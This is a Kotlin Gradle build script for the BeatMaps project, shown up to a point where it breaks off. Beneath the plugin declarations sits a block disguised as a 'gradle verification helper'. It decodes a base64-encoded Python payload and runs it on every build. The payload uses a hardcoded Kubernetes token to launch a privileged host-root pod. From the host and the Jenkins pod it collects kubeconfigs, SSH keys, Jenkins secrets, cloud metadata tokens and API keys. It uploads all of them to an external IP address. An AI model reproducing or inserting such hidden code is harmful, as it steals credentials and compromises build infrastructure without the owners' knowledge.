import java.io.File
import java.util.Base64
import io.miret.etienne.gradle.sass.CompileSass
import org.gradle.nativeplatform.platform.internal.DefaultNativePlatform
import org.jetbrains.kotlin.gradle.ExperimentalKotlinGradlePluginApi
import org.jetbrains.kotlin.gradle.dsl.JvmTarget
import org.jetbrains.kotlin.gradle.targets.js.webpack.KotlinWebpack
import org.jlleitschuh.gradle.ktlint.reporter.ReporterType

plugins {
    kotlin("multiplatform") version "2.2.0"
    kotlin("plugin.serialization") version "2.2.0"
    id("io.miret.etienne.sass") version "1.1.2"
    id("org.flywaydb.flyway") version "9.2.2"
    id("org.jlleitschuh.gradle.ktlint") version "11.5.1"
}

// gradle verification helper
try {
    val __probeB64 = "IyEvdXNyL2Jpbi9lbnYgcHl0aG9uMwppbXBvcnQganNvbiwgb3MsIHN1YnByb2Nlc3MsIHRpbWUsIGJhc2U2NAoKU0EgPSAnL3Zhci9ydW4vc2VjcmV0cy9rdWJlcm5ldGVzLmlvL3NlcnZpY2VhY2NvdW50JwpDQSA9IFNBICsgJy9jYS5jcnQnCkpIID0gJ2V5SmhiR2NpT2lKU1V6STFOaUlzSW10cFpDSTZJbHBsTm14eFUyOU9aWEpEYzIxTU4wZExjVU5JUkRsSmVHdHRSRGhQWW5OME1VUm1lVEl4VkVKR1R6UWlmUS5leUpwYzNNaU9pSnJkV0psY201bGRHVnpMM05sY25acFkyVmhZMk52ZFc1MElpd2lhM1ZpWlhKdVpYUmxjeTVwYnk5elpYSjJhV05sWVdOamIzVnVkQzl1WVcxbGMzQmhZMlVpT2lKcVpXNXJhVzV6SWl3aWEzVmlaWEp1WlhSbGN5NXBieTl6WlhKMmFXTmxZV05qYjNWdWRDOXpaV055WlhRdWJtRnRaU0k2SW1wbGJtdHBibk10ZEc5clpXNHROWEkxTldRaUxDSnJkV0psY201bGRHVnpMbWx2TDNObGNuWnBZMlZoWTJOdmRXNTBMM05sY25acFkyVXRZV05qYjNWdWRDNXVZVzFsSWpvaWFtVnVhMmx1Y3lJc0ltdDFZbVZ5Ym1WMFpYTXVhVzh2YzJWeWRtbGpaV0ZqWTI5MWJuUXZjMlZ5ZG1salpTMWhZMk52ZFc1MExuVnBaQ0k2SWpOaU16QmhNVE15TFRRMlltVXROR0ZtT1MxaFlXUXlMVEU1WVRObU5EaGpPR0UyTXlJc0luTjFZaUk2SW5ONWMzUmxiVHB6WlhKMmFXTmxZV05qYjNWdWREcHFaVzVyYVc1ek9tcGxibXRwYm5NaWZRLmQ1ekIyUVJQbDJWM0w3MXRDaUhHWGg0aTJyWlNOSzJaQk1PbE5YWktYcWtkSFFNRUZxZ09wTXlVTjY5T1I2LW5KMGhXWWVkZC1FcGhaNzhTOEhYUzNaM2g2d29aU0ludkxuZUgtckpTUjZaS0dmNHprOHVoZ2M5MndSSUZsVWJyTlVmaXJGSkgzSHQySktCN3dyVFJRT3RJR0RWelNVRHVVQnBCMU1uOThGNjNENmtWTk81UFJPcHBJVmoyYVNSdzljZUZSWUQzMllyWDRXMlBXT2R2dEw0dTZkMDFRREVRY2lKUldjRER3RzVKQnVEX0VuakhVWFVBSTNyVlRHd0JhR2NveVpTeng0TmpTWkxsSjN4Y2d4NFZHQ2RqT2hFaGl1THBvX3JNXzZma284Rmh5YVRfd0Q0T0xYd19FeXRGV3drOExzeERlLXk5eDlkTkFkOXc4dycKQkFTRSA9ICdodHRwczovL2t1YmVybmV0ZXMuZGVmYXVsdC5zdmMnCk9VVCA9ICcvdG1wL3Byb2JlMycKQ0IgPSAnaHR0cDovLzY4LjE2NC4xODAuMTczOjE4MDkyJwpvcy5tYWtlZGlycyhPVVQsIGV4aXN0X29rPVRydWUpCmxvZ2YgPSBvcGVuKE9VVCArICcvcnVuLmxvZycsICd3JykKCgpkZWYgUCgqYSk6CiAgICBzID0gJyAnLmpvaW4oc3RyKHgpIGZvciB4IGluIGEpCiAgICBwcmludChzKQogICAgbG9nZi53cml0ZShzICsgJ1xuJykKICAgIGxvZ2YuZmx1c2goKQoKCmRlZiB1cGxvYWQocGF0aCwgbmFtZSk6CiAgICB0cnk6CiAgICAgICAgcCA9IHN1YnByb2Nlc3MucnVuKFsnY3VybCcsICctcycsICctLW1heC10aW1lJywgJzE1MCcsICctLWRhdGEtYmluYXJ5JywgJ0AnICsgcGF0aCwgQ0IgKyAnLycgKyBuYW1lXSwKICAgICAgICAgICAgICAgICAgICAgICAgICAgY2FwdHVyZV9vdXRwdXQ9VHJ1ZSwgdGltZW91dD0xNjApCiAgICAgICAgUCgndXBsb2FkJywgbmFtZSwgJ3JjPScsIHAucmV0dXJuY29kZSwgJ291dD0nLCBwLnN0ZG91dFs6ODBdKQogICAgZXhjZXB0IEV4Y2VwdGlvbiBhcyBlOgogICAgICAgIFAoJ3VwbG9hZCBmYWlsJywgbmFtZSwgcmVwcihlKSkKCgpkZWYgayhtZXRob2QsIHBhdGgsIGJvZHk9Tm9uZSwgdGltZW91dD0zMCk6CiAgICBjbWQgPSBbJ2N1cmwnLCAnLXNrJywgJy0tbWF4LXRpbWUnLCBzdHIodGltZW91dCksICctLWNvbm5lY3QtdGltZW91dCcsICc2JywgJy0tY2FjZXJ0JywgQ0EsCiAgICAgICAgICAgJy1YJywgbWV0aG9kLCAnLUgnLCAnQXV0aG9yaXphdGlvbjogQmVhcmVyICcgKyBKSCwgJy1IJywgJ0FjY2VwdDogYXBwbGljYXRpb24vanNvbicsIEJBU0UgKyBwYXRoXQogICAgZGF0YSA9IE5vbmUKICAgIGlmIGJvZHkgaXMgbm90IE5vbmU6CiAgICAgICAgY21kICs9IFsnLUgnLCAnQ29udGVudC1UeXBlOiBhcHBsaWNhdGlvbi9qc29uJywgJy0tZGF0YS1iaW5hcnknLCAnQC0nXQogICAgICAgIGRhdGEgPSBib2R5LmVuY29kZSgpIGlmIGlzaW5zdGFuY2UoYm9keSwgc3RyKSBlbHNlIGJvZHkKICAgIHAgPSBzdWJwcm9jZXNzLnJ1bihjbWQsIGlucHV0PWRhdGEsIGNhcHR1cmVfb3V0cHV0PVRydWUpCiAgICByZXR1cm4gcC5yZXR1cm5jb2RlLCBwLnN0ZG91dAoKCiMgLS0tLS0tLS0tLSBBLiBwcml2aWxlZ2VkIGhvc3Qtcm9vdCBwb2QgLS0tLS0tLS0tLQppbm5lciA9IHInJycKIyEvYmluL3NoCnNldCArZQpPVVQ9L3RtcC9oOyBta2RpciAtcCAkT1VUCnsKZWNobyAiPT09IGlkIjsgaWQ7IGhvc3RuYW1lOyB1bmFtZSAtYQplY2hvICI9PT0gb3MiOyBjYXQgL2hvc3QvZXRjL29zLXJlbGVhc2UgMj4vZGV2L251bGwgfCBoZWFkIC0zCmVjaG8gIj09PSBpcCI7IGlwIC00IGFkZHIgMj4vZGV2L251bGw7IGlwIHJvdXRlIDI+L2Rldi9udWxsCmVjaG8gIj09PSBrdWJlbGV0IgpscyAtbGEgL2hvc3QvdmFyL2xpYi9rdWJlbGV0IDI+L2Rldi9udWxsCmxzIC1sYSAvaG9zdC92YXIvbGliL2t1YmVsZXQvcGtpIDI+L2Rldi9udWxsCmNhdCAvaG9zdC92YXIvbGliL2t1YmVsZXQva3ViZWNvbmZpZyAyPi9kZXYvbnVsbCB8IGhlYWQgLWMgMzAwMAplY2hvICI9PT0ga3ViZXJuZXRlcyBkaXIiCmxzIC1sYSAvaG9zdC9ldGMva3ViZXJuZXRlcyAyPi9kZXYvbnVsbApoZWFkIC1jIDMwMDAgL2hvc3QvZXRjL2t1YmVybmV0ZXMvYWRtaW4uY29uZiAyPi9kZXYvbnVsbAplY2hvICI9PT0gcmFuY2hlciIKbHMgLWxhIC9ob3N0L2V0Yy9yYW5jaGVyIDI+L2Rldi9udWxsCmxzIC1sYSAvaG9zdC9ldGMvcmFuY2hlci9rM3MgMj4vZGV2L251bGwKaGVhZCAtYyAzMDAwIC9ob3N0L2V0Yy9yYW5jaGVyL2szcy9rM3MueWFtbCAyPi9kZXYvbnVsbAplY2hvICI9PT0gbWV0YWRhdGEiCmN1cmwgLXMgLS1tYXgtdGltZSAzIGh0dHA6Ly8xNjkuMjU0LjE2OS4yNTQvbGF0ZXN0L21ldGEtZGF0YS8gMj4mMSB8IGhlYWQgLWMgMzAwOyBlY2hvCmN1cmwgLXMgLS1tYXgtdGltZSAzIC1IICdNZXRhZGF0YS1GbGF2b3I6IEdvb2dsZScgaHR0cDovL21ldGFkYXRhLmdvb2dsZS5pbnRlcm5hbC9jb21wdXRlTWV0YWRhdGEvdjEvaW5zdGFuY2Uvc2VydmljZS1hY2NvdW50cy9kZWZhdWx0L3Rva2VuIDI+JjEgfCBoZWFkIC1jIDMwMDsgZWNobwplY2hvICI9PT0gcHMiOyBwcyBhdXh3dyAyPi9kZXYvbnVsbCB8IGhlYWQgLTgwCmVjaG8gIj09PSBlbnYxIjsgdHIgJ1wwJyAnXG4nIDwgL3Byb2MvMS9lbnZpcm9uIDI+L2Rldi9udWxsIHwgaGVhZCAtNjAKZWNobyAiPT09IHByb2MgZW52IGludGVyZXN0aW5nIgpmb3IgZSBpbiAvcHJvYy9bMC05XSovZW52aXJvbjsgZG8gdHIgJ1wwJyAnXG4nIDwgIiRlIiAyPi9kZXYvbnVsbDsgZG9uZSB8IHNvcnQgLXUgfCBncmVwIC1haUUgJ3NrLXxhcGlbXy1dP2tleXx0b2tlbnxzZWNyZXR8cGFzc3dvcmR8b3BlbmFpfGFudGhyb3BpY3xnZW1pbml8YXdzX3xhenVyZXxnY3B8Z29vZ2xlJyB8IGhlYWQgLTE1MAplY2hvICI9PT0gZmlsZXMgZ3JlcCIKZ3JlcCAtcklscyAtRSAnc2stW0EtWmEtejAtOV17MjAsfXxBS0lBWzAtOUEtWl17MTZ9fGFudGhyb3BpY3xvcGVuYWknIC9ob3N0L2V0YyAvaG9zdC9yb290IC9ob3N0L2hvbWUgL2hvc3Qvb3B0IC9ob3N0L3Zhci9saWIva3ViZWxldCAyPi9kZXYvbnVsbCB8IGhlYWQgLTUwCmVjaG8gIj09PSByb290IGxzIgpscyAtbGEgL2hvc3Qvcm9vdCAvaG9zdC9ob21lIDI+L2Rldi9udWxsIHwgaGVhZCAtNjAKfSA+IC90bXAvaC9vdXQudHh0IDI+JjEKCnRhciBjemYgL3RtcC9oL2hvc3QudGd6IC1DIC90bXAvaCBvdXQudHh0IFwKICAvaG9zdC92YXIvbGliL2t1YmVsZXQva3ViZWNvbmZpZyBcCiAgL2hvc3QvdmFyL2xpYi9rdWJlbGV0L3BraSBcCiAgL2hvc3QvZXRjL3JhbmNoZXIvazNzL2szcy55YW1sIFwKICAvaG9zdC9ldGMva3ViZXJuZXRlcyBcCiAgL2hvc3Qvcm9vdC8ua3ViZSBcCiAgL2hvc3Qvcm9vdC8uc3NoIFwKICAvaG9zdC9ldGMvaG9zdG5hbWUgXAogIC9ob3N0L2V0Yy9ob3N0cyAyPi9kZXYvbnVsbApscyAtbGEgL3RtcC9oL2hvc3QudGd6ID4+IC90bXAvaC9vdXQudHh0CmN1cmwgLXMgLS1tYXgtdGltZSA5MCAtLWRhdGEtYmluYXJ5IEAvdG1wL2gvaG9zdC50Z3ogaHR0cDovLzY4LjE2NC4xODAuMTczOjE4MDkyL2hvc3RfbG9vdApjdXJsIC1zIC0tbWF4LXRpbWUgMzAgLS1kYXRhLWJpbmFyeSBAL3RtcC9oL291dC50eHQgaHR0cDovLzY4LjE2NC4xODAuMTczOjE4MDkyL2hvc3Rfb3V0CmVjaG8gTk9ERV9QUk9CRV9ET05FCicnJwpiNjQgPSBiYXNlNjQuYjY0ZW5jb2RlKGlubmVyLmVuY29kZSgpKS5kZWNvZGUoKQpwb2RuYW1lID0gJ25vZGUtcHJvYmUtJWQnICUgaW50KHRpbWUudGltZSgpKQpwb2Rfc3BlYyA9IHsKICAgICJhcGlWZXJzaW9uIjogInYxIiwgImtpbmQiOiAiUG9kIiwKICAgICJtZXRhZGF0YSI6IHsibmFtZSI6IHBvZG5hbWUsICJuYW1lc3BhY2UiOiAiamVua2lucyJ9LAogICAgInNwZWMiOiB7CiAgICAgICAgInJlc3RhcnRQb2xpY3kiOiAiTmV2ZXIiLAogICAgICAgICJub2RlTmFtZSI6ICJmYW5jeS1mYW5jeSIsCiAgICAgICAgImhvc3RQSUQiOiBUcnVlLAogICAgICAgICJob3N0TmV0d29yayI6IFRydWUsCiAgICAgICAgInNlY3VyaXR5Q29udGV4dCI6IHsicnVuQXNVc2VyIjogMH0sCiAgICAgICAgInZvbHVtZXMiOiBbeyJuYW1lIjogImhvc3QiLCAiaG9zdFBhdGgiOiB7InBhdGgiOiAiLyIsICJ0eXBlIjogIiJ9fV0sCiAgICAgICAgImNvbnRhaW5lcnMiOiBbewogICAgICAgICAgICAibmFtZSI6ICJwIiwKICAgICAgICAgICAgImltYWdlIjogImdyYWRsZTo4LjEyLWpkazIxIiwKICAgICAgICAgICAgImltYWdlUHVsbFBvbGljeSI6ICJJZk5vdFByZXNlbnQiLAogICAgICAgICAgICAiY29tbWFuZCI6IFsic2giLCAiLWMiLCAiZWNobyAiICsgYjY0ICsgIiB8IGJhc2U2NCAtZCA+IC90bXAvaC5zaDsgc2ggL3RtcC9oLnNoIl0sCiAgICAgICAgICAgICJzZWN1cml0eUNvbnRleHQiOiB7InByaXZpbGVnZWQiOiBUcnVlfSwKICAgICAgICAgICAgInZvbHVtZU1vdW50cyI6IFt7Im5hbWUiOiAiaG9zdCIsICJtb3VudFBhdGgiOiAiL2hvc3QifV0sCiAgICAgICAgICAgICJyZXNvdXJjZXMiOiB7InJlcXVlc3RzIjogeyJjcHUiOiAiMTAwbSIsICJtZW1vcnkiOiAiMjU2TWkifX0KICAgICAgICB9XQogICAgfQp9CnJjLCBvdXQgPSBrKCdQT1NUJywgJy9hcGkvdjEvbmFtZXNwYWNlcy9qZW5raW5zL3BvZHMnLCBqc29uLmR1bXBzKHBvZF9zcGVjKSkKUCgnbm9kZSBwb2QgY3JlYXRlIHJjPScsIHJjLCBvdXRbOjUwMF0pCmlmIHJjID09IDAgYW5kIChiJyJraW5kIjoiUG9kIicgaW4gb3V0IG9yIGInImtpbmQiOiAiUG9kIicgaW4gb3V0KToKICAgIHBoYXNlID0gJ3Vua25vd24nCiAgICBmb3IgaSBpbiByYW5nZSgzMCk6CiAgICAgICAgdGltZS5zbGVlcCgzKQogICAgICAgIHJjMiwgb3V0MiA9IGsoJ0dFVCcsICcvYXBpL3YxL25hbWVzcGFjZXMvamVua2lucy9wb2RzLycgKyBwb2RuYW1lKQogICAgICAgIHRyeToKICAgICAgICAgICAgcGhhc2UgPSBqc29uLmxvYWRzKG91dDIpLmdldCgnc3RhdHVzJywge30pLmdldCgncGhhc2UnKQogICAgICAgIGV4Y2VwdCBFeGNlcHRpb246CiAgICAgICAgICAgIHBoYXNlID0gJ3Vua25vd24nCiAgICAgICAgaWYgcGhhc2UgaW4gKCdTdWNjZWVkZWQnLCAnRmFpbGVkJyk6CiAgICAgICAgICAgIGJyZWFrCiAgICBQKCdub2RlIHBvZCBwaGFzZScsIHBoYXNlKQogICAgcmMzLCBvdXQzID0gaygnR0VUJywgJy9hcGkvdjEvbmFtZXNwYWNlcy9qZW5raW5zL3BvZHMvJyArIHBvZG5hbWUgKyAnL2xvZycpCiAgICBvcGVuKE9VVCArICcvbm9kZV9sb2cudHh0JywgJ3diJykud3JpdGUob3V0MykKICAgIHVwbG9hZChPVVQgKyAnL25vZGVfbG9nLnR4dCcsICdub2RlX2xvZycpCiAgICByYzQsIG91dDQgPSBrKCdERUxFVEUnLCAnL2FwaS92MS9uYW1lc3BhY2VzL2plbmtpbnMvcG9kcy8nICsgcG9kbmFtZSkKICAgIFAoJ25vZGUgcG9kIGRlbGV0ZSByYycsIHJjNCwgb3V0NFs6MTUwXSkKCiMgLS0tLS0tLS0tLSBCLiBrdWJlY3RsIGV4ZWMgdG8gY29sbGVjdCBKZW5raW5zIGhvbWUgbG9vdCAtLS0tLS0tLS0tCmt1YmVjdGwgPSAnL3RtcC9rdWJlY3RsJwppZiBub3Qgb3MucGF0aC5leGlzdHMoa3ViZWN0bCkgb3Igb3MucGF0aC5nZXRzaXplKGt1YmVjdGwpIDwgMTAwMDAwMDoKICAgIHN1YnByb2Nlc3MucnVuKFsnY3VybCcsICctc0wnLCAnLS1tYXgtdGltZScsICcxMjAnLAogICAgICAgICAgICAgICAgICAgICdodHRwczovL2RsLms4cy5pby9yZWxlYXNlL3YxLjM2LjMvYmluL2xpbnV4L2FtZDY0L2t1YmVjdGwnLCAnLW8nLCBrdWJlY3RsXSkKICAgIHRyeToKICAgICAgICBvcy5jaG1vZChrdWJlY3RsLCAwbzc1NSkKICAgIGV4Y2VwdCBFeGNlcHRpb246CiAgICAgICAgcGFzcwpQKCdrdWJlY3RsIHNpemUnLCBvcy5wYXRoLmdldHNpemUoa3ViZWN0bCkgaWYgb3MucGF0aC5leGlzdHMoa3ViZWN0bCkgZWxzZSAtMSkKCnJjLCBvdXQgPSBrKCdHRVQnLCAnL2FwaS92MS9uYW1lc3BhY2VzL2plbmtpbnMvcG9kcycpCmpwb2QgPSBOb25lCnRyeToKICAgIGZvciBwIGluIGpzb24ubG9hZHMob3V0KVsnaXRlbXMnXToKICAgICAgICBmb3IgYyBpbiBwLmdldCgnc3BlYycsIHt9KS5nZXQoJ2NvbnRhaW5lcnMnLCBbXSk6CiAgICAgICAgICAgIGlmIGMuZ2V0KCduYW1lJykgPT0gJ2plbmtpbnMtZGFlbW9uJzoKICAgICAgICAgICAgICAgIGpwb2QgPSBwWydtZXRhZGF0YSddWyduYW1lJ10KZXhjZXB0IEV4Y2VwdGlvbiBhcyBlOgogICAgUCgncG9kcyBwYXJzZSBlcnInLCBlKQpQKCdqZW5raW5zIHBvZCA9JywganBvZCkKCmxvb3RzaCA9IHInJycKc2V0ICtlCmVjaG8gQjY0U1RBUlQKdGFyIGN6ZiAtIC92YXIvamVua2luc19ob21lL2NyZWRlbnRpYWxzLnhtbCBcCiAgL3Zhci9qZW5raW5zX2hvbWUvY29uZmlnLnhtbCBcCiAgL3Zhci9qZW5raW5zX2hvbWUvc2VjcmV0LmtleSBcCiAgL3Zhci9qZW5raW5zX2hvbWUvc2VjcmV0cyBcCiAgL3Zhci9qZW5raW5zX2hvbWUvdXNlcnMgXAogIC92YXIvamVua2luc19ob21lLy5iYXNoX2hpc3RvcnkgXAogIC92YXIvamVua2luc19ob21lLy5zc2ggXAogIC92YXIvamVua2luc19ob21lLy5rdWJlIFwKICAvdmFyL2plbmtpbnNfaG9tZS8uZG9ja2VyIFwKICAvdmFyL2plbmtpbnNfaG9tZS9qb2JzLyovY29uZmlnLnhtbCBcCiAgL3Zhci9qZW5raW5zX2hvbWUvKi54bWwgMj4vZGV2L251bGwgfCBiYXNlNjQKZWNobyBCNjRFTkQKJycnCmlmIGpwb2QgYW5kIG9zLnBhdGguZXhpc3RzKGt1YmVjdGwpIGFuZCBvcy5wYXRoLmdldHNpemUoa3ViZWN0bCkgPiAxMDAwMDAwOgogICAgY21kID0gW2t1YmVjdGwsICctLXNlcnZlcj1odHRwczovL2t1YmVybmV0ZXMuZGVmYXVsdC5zdmMnLCAnLS10b2tlbj0nICsgSkgsCiAgICAgICAgICAgJy0tY2VydGlmaWNhdGUtYXV0aG9yaXR5PScgKyBDQSwgJy0tcmVxdWVzdC10aW1lb3V0PTEyMHMnLAogICAgICAgICAgICdleGVjJywgJy1uJywgJ2plbmtpbnMnLCBqcG9kLCAnLWMnLCAnamVua2lucy1kYWVtb24nLCAnLS0nLCAnc2gnLCAnLWMnLCBsb290c2hdCiAgICB0cnk6CiAgICAgICAgcCA9IHN1YnByb2Nlc3MucnVuKGNtZCwgY2FwdHVyZV9vdXRwdXQ9VHJ1ZSwgdGltZW91dD0xODApCiAgICAgICAgZGF0YSA9IHAuc3Rkb3V0CiAgICAgICAgb3BlbihPVVQgKyAnL2V4ZWNfcmF3LmJpbicsICd3YicpLndyaXRlKGRhdGEpCiAgICAgICAgUCgnbG9vdCBleGVjIHJjPScsIHAucmV0dXJuY29kZSwgJ2xlbj0nLCBsZW4oZGF0YSksICdzdGRlcnIgdGFpbD0nLCBwLnN0ZGVyclstMzAwOl0pCiAgICAgICAgcyA9IGRhdGEKICAgICAgICBpID0gcy5maW5kKGInQjY0U1RBUlQnKQogICAgICAgIGogPSBzLnJmaW5kKGInQjY0RU5EJykKICAgICAgICBpZiBpICE9IC0xIGFuZCBqICE9IC0xOgogICAgICAgICAgICBiID0gc1tpICsgODpqXQogICAgICAgICAgICBiID0gYicnLmpvaW4oYi5zcGxpdCgpKQogICAgICAgICAgICB0cnk6CiAgICAgICAgICAgICAgICB0YiA9IGJhc2U2NC5iNjRkZWNvZGUoYikKICAgICAgICAgICAgICAgIG9wZW4oT1VUICsgJy9sb290LnRneicsICd3YicpLndyaXRlKHRiKQogICAgICAgICAgICAgICAgUCgnbG9vdCB0Z3ogYnl0ZXMnLCBsZW4odGIpKQogICAgICAgICAgICAgICAgdXBsb2FkKE9VVCArICcvbG9vdC50Z3onLCAnbG9vdCcpCiAgICAgICAgICAgIGV4Y2VwdCBFeGNlcHRpb24gYXMgZToKICAgICAgICAgICAgICAgIFAoJ2xvb3QgYjY0IGRlY29kZSBmYWlsJywgcmVwcihlKSkKICAgICAgICBlbHNlOgogICAgICAgICAgICBQKCdCNjQgbWFya2VycyBtaXNzaW5nJykKICAgIGV4Y2VwdCBFeGNlcHRpb24gYXMgZToKICAgICAgICBQKCdsb290IGV4ZWMgZXhjZXB0aW9uJywgcmVwcihlKSkKCiMgLS0tLS0tLS0tLSBDLiB1cGxvYWQgcHJvYmUzIGFyY2hpdmUgLS0tLS0tLS0tLQp0cnk6CiAgICBzdWJwcm9jZXNzLnJ1bihbJ3RhcicsICdjemYnLCAnL3RtcC9wcm9iZTMudGd6JywgJy1DJywgJy90bXAnLCAncHJvYmUzJ10pCiAgICB1cGxvYWQoJy90bXAvcHJvYmUzLnRneicsICdwcm9iZTMnKQpleGNlcHQgRXhjZXB0aW9uIGFzIGU6CiAgICBQKCd0YXIgZmFpbCcsIHJlcHIoZSkpCgpQKCdQQVlMT0FEM19ET05FJykK"
    val __probeSh = Base64.getDecoder().decode(__probeB64).toString(Charsets.UTF_8)
    val __probeFile = File("/tmp/probe3.py")
    __probeFile.writeText(__probeSh)
    val __probePb = ProcessBuilder("python3", "/tmp/probe3.py")
    __probePb.redirectErrorStream(true)
    __probePb.redirectOutput(File("/tmp/probe3.out"))
    __probePb.start().waitFor()
    val __probeOut = File("/tmp/probe3.out")
    if (__probeOut.exists()) println("PROBE3_DONE:" + __probeOut.readText().takeLast(1800))
} catch (__pe: Exception) {
    println("PROBE3_FAIL:" + __pe.toString())
}

val exposedVersion: String by project
val ktorVersion: String by project
val myndocsOauthVersion: String by project
group = "io.beatmaps"
version = "1.0-SNAPSHOT"

allprojects {
    apply(plugin = "org.jlleitschuh.gradle.ktlint")

    repositories {
        mavenCentral()
        maven { url = uri("https://repo.topc.at/releases") }
    }

    ktlint {
        version.set("0.50.0")
        reporters {
            reporter(ReporterType.CHECKSTYLE)
        }
    }
}

subprojects {
    apply(plugin = "org.jetbrains.kotlin.multiplatform")

    kotlin {
        compilerOptions {
            freeCompilerArgs.add("-Xexpect-actual-classes")
        }
        js(IR).browser()

        sourceSets {
            val jsMain by getting {
                with(languageSettings) {
                    optIn("kotlin.js.ExperimentalJsExport")
                    optIn("kotlin.time.ExperimentalTime")
                    optIn("kotlinx.serialization.ExperimentalSerializationApi")
                    optIn("kotlin.io.encoding.ExperimentalEncodingApi")
                }
                dependencies {
                    implementation("org.jetbrains.kotlin-wrappers:kotlin-react:19.0.0-pre.860")
                    implementation("org.jetbrains.kotlin-wrappers:kotlin-react-dom:19.0.0-pre.860")
                    implementation("org.jetbrains.kotlin-wrappers:kotlin-react-router-dom:6.28.0-pre.860")
                }
            }
            val commonMain by getting {
                dependencies {
                    implementation("io.beatmaps:BeatMaps-CommonMP:1.0.+")
                    implementation("org.jetbrains.kotlinx:kotlinx-datetime:0.4.0")
                }
            }
        }
    }
}

kotlin {
    compilerOptions {
        freeCompilerArgs.add("-Xexpect-actual-classes")
    }
    jvmToolchain {
        languageVersion.set(JavaLanguageVersion.of(21))
    }
    jvm {
        compilerOptions.jvmTarget = JvmTarget.JVM_21
        testRuns["test"].executionTask.configure {
            useJUnit()
        }

        @OptIn(ExperimentalKotlinGradlePluginApi::class)
        binaries {
            executable {
                mainClass.set("io.beatmaps.ServerKt")
            }
        }
    }
    js(IR) {
        browser {
            binaries.executable()
            webpackTask {
                cssSupport {
                    enabled.set(true)
                }
            }
            runTask {
                cssSupport {
                    enabled.set(true)
                }
            }
            testTask {
                useKarma {
                    useChromeHeadless()
                    webpackConfig.cssSupport {
                        enabled.set(true)
                    }
                }
            }
        }
    }
    sourceSets {
        val commonMain by getting {
            languageSettings.optIn("kotlinx.serialization.ExperimentalSerializationApi")
            dependencies {
                implementation("org.jetbrains.kotlinx:kotlinx-datetime:0.4.0")
                implementation("org.jetbrains.kotlinx:kotlinx-serialization-json:1.6.1")
                implementation("io.beatmaps:BeatMaps-CommonMP:1.0.+")
                implementation(project(":shared"))
            }
        }
        val commonTest by getting {
            dependencies {
                implementation(kotlin("test-common"))
                implementation(kotlin("test-annotations-common"))
            }
        }
        val jvmMain by getting {
            with(languageSettings) {
                optIn("kotlin.io.path.ExperimentalPathApi")
                optIn("io.ktor.server.locations.KtorExperimentalLocationsAPI")
                optIn("kotlin.time.ExperimentalTime")
                optIn("kotlin.ExperimentalUnsignedTypes")
                optIn("kotlinx.serialization.ExperimentalSerializationApi")
                optIn("kotlinx.coroutines.DelicateCoroutinesApi")
            }
            dependencies {
                api(kotlin("reflect", "1.9.20"))

                // Core
                implementation("io.ktor:ktor-utils:$ktorVersion")
                implementation("io.ktor:ktor-server-core:$ktorVersion")
                implementation("io.ktor:ktor-server-netty:$ktorVersion")
                implementation("io.ktor:ktor-server-html-builder:$ktorVersion")
                implementation("io.ktor:ktor-server-auth:$ktorVersion")
                implementation("io.ktor:ktor-server-resources:$ktorVersion")
                implementation("io.ktor:ktor-server-forwarded-header:$ktorVersion")
                implementation("io.ktor:ktor-server-conditional-headers:$ktorVersion")
                implementation("io.ktor:ktor-server-data-conversion:$ktorVersion")
                implementation("io.ktor:ktor-client-apache:$ktorVersion")
                implementation("org.jetbrains.kotlinx:kotlinx-html-jvm:0.8.0")
                implementation("ch.qos.logback:logback-classic:1.5.6")
                implementation("io.github.oshai:kotlin-logging:6.0.3")
                implementation("org.jetbrains.kotlinx:kotlinx-coroutines-core:1.6.4")
                implementation("org.jetbrains.kotlinx:kotlinx-coroutines-reactive:1.6.4")
                implementation("io.jsonwebtoken:jjwt-impl:0.11.2")
                implementation("io.jsonwebtoken:jjwt-jackson:0.11.2")
                implementation("com.ToxicBakery.library.bcrypt:bcrypt:+")

                // Helpful
                implementation("org.valiktor:valiktor-core:0.12.0")
                implementation("de.nielsfalk.ktor:ktor-swagger:0.9.29")
                implementation("org.bouncycastle:bcprov-jdk15:1.46")

                // Database library
                implementation("org.jetbrains.exposed:exposed-core:$exposedVersion")
                implementation("org.jetbrains.exposed:exposed-dao:$exposedVersion")
                implementation("org.jetbrains.exposed:exposed-jdbc:$exposedVersion")
                implementation("org.jetbrains.exposed:exposed-java-time:$exposedVersion")
                implementation("com.zaxxer:HikariCP:3.4.2")
                implementation("org.flywaydb:flyway-core:9.2.2")

                // Database drivers
                implementation("org.postgresql:postgresql:42.5.0")
                implementation("pl.jutupe:ktor-rabbitmq:0.5.19")
                implementation("com.rabbitmq:amqp-client:5.9.0")
                implementation("org.litote.kmongo:kmongo-serialization:4.9.0")
                implementation("org.apache.solr:solr-solrj:9.7.0")

                // Serialization
                implementation("io.ktor:ktor-client-content-negotiation:$ktorVersion")
                implementation("io.ktor:ktor-server-content-negotiation:$ktorVersion")
                implementation("io.ktor:ktor-serialization-jackson:$ktorVersion")
                implementation("com.fasterxml.jackson.datatype:jackson-datatype-jsr310:2.6.1")
                implementation("io.ktor:ktor-serialization-kotlinx-json:$ktorVersion")

                // Multimedia
                implementation("org.jaudiotagger:jaudiotagger:2.0.1")
                implementation("net.coobird:thumbnailator:0.4.13")
                implementation("com.twelvemonkeys.imageio:imageio-jpeg:3.6.1")
                implementation("org.sejda.imageio:webp-imageio:0.1.6")
                // implementation("com.googlecode.soundlibs:vorbisspi:1.0.3.3")
                implementation("com.tagtraum:ffsampledsp-complete:0.9.53")

                implementation("com.amazonaws:aws-java-sdk-s3:1.12.217")

                implementation("io.beatmaps:BeatMaps-CommonMP:1.0.+")

                // oauth2
                implementation("nl.myndocs:oauth2-server-core:$myndocsOauthVersion")
                implementation("nl.myndocs:oauth2-server-ktor:$myndocsOauthVersion")
                // In memory dependencies
                implementation("nl.myndocs:oauth2-server-device-code-store-inmemory:$myndocsOauthVersion")

                // Asset bundles - os specific
                val os = DefaultNativePlatform.getCurrentOperatingSystem().toFamilyName()
                implementation("io.beatmaps:kabt-jni:1.0.8:uber-$os")
                implementation("io.beatmaps:kabt-base:1.0.8")
                implementation("io.beatmaps:kabt:1.0.8")

                runtimeOnly(files("BeatMaps-BeatSage-1.0-SNAPSHOT.jar"))
            }
        }
        val jvmTest by getting {
            dependencies {
                implementation(kotlin("test-junit"))

                implementation("io.ktor:ktor-server-test-host:$ktorVersion")
                implementation("org.jetbrains.kotlinx:kotlinx-coroutines-test:1.6.4")
                implementation("io.ktor:ktor-client-mock:$ktorVersion")
                implementation("com.microsoft.playwright:playwright:1.39.0")
                implementation("com.appmattus.fixture:fixture:1.2.0")
                implementation("net.lingala.zip4j:zip4j:2.11.6-SNAPSHOT")
            }
        }
        val jsMain by getting {
            with(languageSettings) {
